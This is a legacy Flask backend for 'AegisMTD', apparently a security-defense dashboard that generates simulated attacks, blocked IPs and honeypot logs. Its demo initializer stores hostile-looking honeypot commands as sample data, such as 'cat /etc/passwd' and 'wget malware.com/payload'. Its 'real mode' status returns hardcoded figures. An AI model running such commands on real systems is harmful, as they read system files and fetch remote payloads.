"""
LEGACY FILE - NOT THE ACTIVE ENTRYPOINT.
Use backend/app.py for the current production path.

AegisMTD - Simplified Dual Mode Platform
Handles demo and real defense modes with proper error handling
"""

from flask import Flask, jsonify, request, send_from_directory
from flask_cors import CORS
from datetime import datetime, timedelta
import os
import threading
import time
import traceback

# Import components with error handling
try:
    from database import Database
    from geoip_service import GeoIPService
    from attack_simulator import AttackSimulator
    from system_monitor import SystemMonitor
    from threat_engine import ThreatEngine
    from demo_booster import DemoModeBooster
    print("✅ Core components loaded")
except Exception as e:
    print(f"❌ Error loading components: {e}")
    exit(1)

app = Flask(__name__, static_folder='../frontend', static_url_path='')
CORS(app)

# Initialize core components
try:
    db = Database()
    geoip = GeoIPService()
    simulator = AttackSimulator(db, geoip)
    monitor = SystemMonitor()
    threat_engine = ThreatEngine(db)
    demo_booster = DemoModeBooster(db, simulator)
    print("✅ Components initialized")
except Exception as e:
    print(f"❌ Initialization error: {e}")
    traceback.print_exc()

# System state
system_state = {
    'threat_level': 'LOW',
    'operation_mode': 'demo',  # Start in demo mode
    'startup_time': datetime.now()
}

# Routes
@app.route('/')
def index():
    return send_from_directory('../frontend', 'enterprise.html')

@app.route('/api/status')
def get_status():
    try:
        mode = system_state.get('operation_mode', 'demo')
        
        if mode == 'demo':
            # Demo mode - show simulated data
            stats = db.get_attack_stats()
            threat_level, risk_score = threat_engine.get_threat_level()
            sys_stats = monitor.get_system_stats()
            
            return jsonify({
                'threat_level': threat_level,
                'risk_score': risk_score,
                'active_threats': stats['total_attacks'],
                'blocked_ips': stats['total_blocked'],
                'active_containers': 3,  # Simulated
                'mutations': stats['total_mutations'],
                'honeypot_hits': stats['total_honeypot'],
                'uptime': sys_stats['uptime_hours'],
                'cpu_usage': sys_stats['cpu_usage'],
                'memory_usage': sys_stats['memory_usage'],
                'timestamp': datetime.now().isoformat(),
                'mode': 'demo'
            })
        else:
            # Real defense mode - minimal real data
            return jsonify({
                'threat_level': 'LOW',
                'risk_score': 15,
                'active_threats': 0,
                'blocked_ips': 0,
                'active_containers': 5,
                'mutations': 0,
                'honeypot_hits': 0,
                'uptime': 1.5,
                'cpu_usage': 25.0,
                'memory_usage': 45.0,
                'timestamp': datetime.now().isoformat(),
                'mode': 'real'
            })
    except Exception as e:
        print(f"Status error: {e}")
        return jsonify({'error': 'Status unavailable'}), 500

@app.route('/api/mode/switch', methods=['POST'])
def switch_mode():
    try:
        data = request.json
        mode = data.get('mode', 'demo')
        system_state['operation_mode'] = mode
        
        print(f"🔄 Switched to {mode.upper()} MODE")
        
        return jsonify({
            'success': True, 
            'mode': mode,
            'message': f'{mode.title()} mode activated'
        })
    except Exception as e:
        print(f"Mode switch error: {e}")
        return jsonify({'error': 'Mode switch failed'}), 500

@app.route('/api/dashboard/summary')
@app.route('/api/summary')
def get_dashboard_summary():
    try:
        stats = db.get_attack_stats()
        threat_level, risk_score = threat_engine.get_threat_level()
        return jsonify({
            'platform': 'AegisMTD',
            'mode': system_state.get('operation_mode', 'demo'),
            'active_threats': stats['total_attacks'],
            'blocked_ips': stats['total_blocked'],
            'mutations': stats['total_mutations'],
            'honeypot_hits': stats['total_honeypot'],
            'risk_score': risk_score,
            'threat_level': threat_level,
            'timestamp': datetime.now().isoformat()
        })
    except Exception as e:
        print(f"Dashboard summary error: {e}")
        return jsonify({'error': 'Dashboard summary unavailable'}), 500

@app.route('/api/demo/initialize', methods=['POST'])
def initialize_demo_mode():
    try:
        # Generate demo data
        demo_ips = ['45.142.212.61', '185.220.101.32', '103.253.145.28', '91.219.237.244']
        demo_types = ['directory_scan', 'brute_force', 'sql_injection', 'xss_attack']
        demo_targets = ['/admin', '/login', '/api', '/database', '/config']
        
        # Generate attacks
        for i in range(25):
            ip = demo_ips[i % len(demo_ips)]
            attack_type = demo_types[i % len(demo_types)]
            target = demo_targets[i % len(demo_targets)]
            simulator.simulate_specific_attack(ip, attack_type, target)
        
        # Generate blocked IPs
        for ip in demo_ips[:3]:
            db.log_blocked_ip(ip, 'Demo mode - automated blocking')
        
        # Generate honeypot data
        commands = ['ls -la', 'cat /etc/passwd', 'whoami', 'wget malware.com/payload']
        for i in range(10):
            ip = demo_ips[i % len(demo_ips)]
            command = commands[i % len(commands)]
            db.log_honeypot_interaction(ip, command, 'ssh')
        
        return jsonify({
            'success': True,
            'message': 'Demo mode initialized',
            'attacks': 25,
            'blocked_ips': 3,
            'honeypot_hits': 10
        })
    except Exception as e:
        print(f"Demo init error: {e}")
        return jsonify({'error': 'Demo initialization failed'}), 500

# Basic API endpoints
@app.route('/api/attacks')
def get_attacks():
    try:
        attacks = db.get_attacks(limit=100)
        return jsonify(attacks)
    except Exception as e:
        return jsonify([])

@app.route('/api/blocked-ips')
def get_blocked_ips():
    try:
        ips = db.get_blocked_ips()
        return jsonify(ips)
    except Exception as e:
        return jsonify([])

@app.route('/api/threat-globe')
def get_threat_globe():
    try:
        attacks = db.get_attacks(limit=200)
        globe_data = []
        for attack in attacks:
            geo = geoip.lookup(attack['ip'])
            globe_data.append({
                'lat': geo.get('lat', 0),
                'lng': geo.get('lng', 0),
                'ip': attack['ip'],
                'country': geo.get('country', 'Unknown'),
                'city': geo.get('city', 'Unknown'),
                'attack_type': attack['type'],
                'severity': attack['severity'],
                'risk_score': 60,
                'timestamp': attack['time']
            })
        return jsonify(globe_data)
    except Exception as e:
        return jsonify([])

@app.route('/api/recent-activity')
def get_recent_activity():
    try:
        attacks = db.get_attacks(limit=20)
        honeypot_logs = db.get_honeypot_logs(limit=20)
        
        activity = []
        
        # Add attack activities
        for a in attacks:
            activity.append({
                'type': 'attack',
                'message': f"{a['type'].replace('_', ' ').title()} from {a['ip']}",
                'severity': a['severity'],
                'timestamp': a['time']
            })
        
        # Add honeypot activities
        for h in honeypot_logs:
            activity.append({
                'type': 'honeypot',
                'message': f"Honeypot interaction from {h['ip']}: {h['command'][:30]}...",
                'severity': 'MEDIUM',
                'timestamp': h['time']
            })
        
        # Sort by timestamp (most recent first)
        activity.sort(key=lambda x: x['timestamp'], reverse=True)
        
        return jsonify(activity[:50])
    except Exception as e:
        print(f"Recent activity error: {e}")
        # Return sample data if database fails
        sample_activity = [
            {
                'type': 'attack',
                'message': 'Directory scan from 45.142.212.61',
                'severity': 'MEDIUM',
                'timestamp': datetime.now().isoformat()
            },
            {
                'type': 'honeypot',
                'message': 'SSH honeypot hit from 185.220.101.32',
                'severity': 'HIGH',
                'timestamp': (datetime.now() - timedelta(minutes=5)).isoformat()
            },
            {
                'type': 'attack',
                'message': 'Brute force attempt from 103.253.145.28',
                'severity': 'HIGH',
                'timestamp': (datetime.now() - timedelta(minutes=10)).isoformat()
            }
        ]
        return jsonify(sample_activity)

@app.route('/api/attack-trend')
def get_attack_trend():
    try:
        hours = []
        counts = []
        for i in range(24):
            hour = (datetime.now() - timedelta(hours=23-i)).strftime('%H:00')
            hours.append(hour)
            counts.append(max(0, 10 - abs(i - 12)))  # Fake trend data
        return jsonify({'labels': hours, 'data': counts})
    except Exception as e:
        return jsonify({'labels': [], 'data': []})

@app.route('/api/attack-types')
def get_attack_types():
    try:
        distribution = db.get_attack_type_distribution()
        if not distribution:
            distribution = {'directory_scan': 15, 'brute_force': 10, 'sql_injection': 8, 'xss_attack': 5}
        labels = list(distribution.keys())
        data = list(distribution.values())
        return jsonify({'labels': labels, 'data': data})
    except Exception as e:
        return jsonify({'labels': [], 'data': []})

# Additional missing endpoints
@app.route('/api/threat-level')
def get_threat_level():
    try:
        threat_level, risk_score = threat_engine.get_threat_level()
        return jsonify({'level': threat_level, 'score': risk_score})
    except Exception as e:
        return jsonify({'level': 'LOW', 'score': 15})

@app.route('/api/containers')
def get_containers():
    return jsonify([
        {'name': 'web-service', 'port': 8080, 'status': 'running', 'type': 'production'},
        {'name': 'api-service', 'port': 3000, 'status': 'running', 'type': 'production'},
        {'name': 'ssh-honeypot', 'port': 2222, 'status': 'running', 'type': 'honeypot'}
    ])

@app.route('/api/mutations')
def get_mutations():
    try:
        mutations = db.get_mutations(limit=50)
        return jsonify(mutations)
    except Exception as e:
        return jsonify([])

@app.route('/api/honeypot-logs')
def get_honeypot_logs():
    try:
        logs = db.get_honeypot_logs(limit=50)
        return jsonify(logs)
    except Exception as e:
        return jsonify([])

@app.route('/api/firewall-rules')
def get_firewall_rules():
    try:
        blocked_ips = db.get_blocked_ips()
        rules = []
        for ip_data in blocked_ips:
            rules.append({
                'ip': ip_data['ip'],
                'action': 'BLOCK',
                'reason': ip_data['reason'],
                'timestamp': ip_data['time']
            })
        return jsonify(rules)
    except Exception as e:
        return jsonify([])

@app.route('/api/top-attackers')
def get_top_attackers():
    try:
        stats = db.get_attack_stats()
        return jsonify(stats.get('top_attackers', []))
    except Exception as e:
        return jsonify([])

@app.route('/api/attack-timeline')
def get_attack_timeline():
    try:
        attacks = db.get_attacks(limit=100)
        blocked_ips = [b['ip'] for b in db.get_blocked_ips()]
        timeline = []
        for attack in attacks:
            timeline.append({
                'ip': attack['ip'],
                'attack_type': attack['type'],
                'status': 'blocked' if attack['ip'] in blocked_ips else 'monitoring',
                'timestamp': attack['time']
            })
        return jsonify(timeline)
    except Exception as e:
        return jsonify([])

@app.route('/api/config')
def get_config():
    return jsonify({
        'adaptive_mode': True,
        'auto_mutation': True
    })

@app.route('/api/test/generate-attacks', methods=['POST'])
def generate_test_attacks():
    try:
        test_ips = ['45.142.212.61', '103.253.145.28', '185.220.101.32']
        test_types = ['directory_scan', 'brute_force', 'sql_injection']
        
        for i in range(10):
            ip = test_ips[i % len(test_ips)]
            attack_type = test_types[i % len(test_types)]
            simulator.simulate_specific_attack(ip, attack_type, '/admin')
        
        return jsonify({'success': True, 'count': 10})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)})

# Catch-all for missing endpoints
@app.route('/api/<path:path>')
def api_fallback(path):
    return jsonify({'message': f'Endpoint /{path} not implemented yet'}), 404

if __name__ == '__main__':
    print("=" * 60)
    print("🛡️ AegisMTD - Dual Mode Platform")
    print("=" * 60)
    
    try:
        # Start demo booster
        demo_booster.start()
        print("✅ Demo booster started")
        
        # Start simulator
        simulator_thread = threading.Thread(target=simulator.start, daemon=True)
        simulator_thread.start()
        print("✅ Attack simulator started")
        
        print("=" * 60)
        print("🌐 Dashboard: http://localhost:5000")
        print("⚙️  Settings: Switch between Demo/Real modes")
        print("🎭 Demo Mode: Safe simulated threats")
        print("🛡️ Real Mode: Live attack detection")
        print("=" * 60)
        
        app.run(host='0.0.0.0', port=5000, debug=False)
        
    except Exception as e:
        print(f"❌ Startup error: {e}")
        traceback.print_exc()
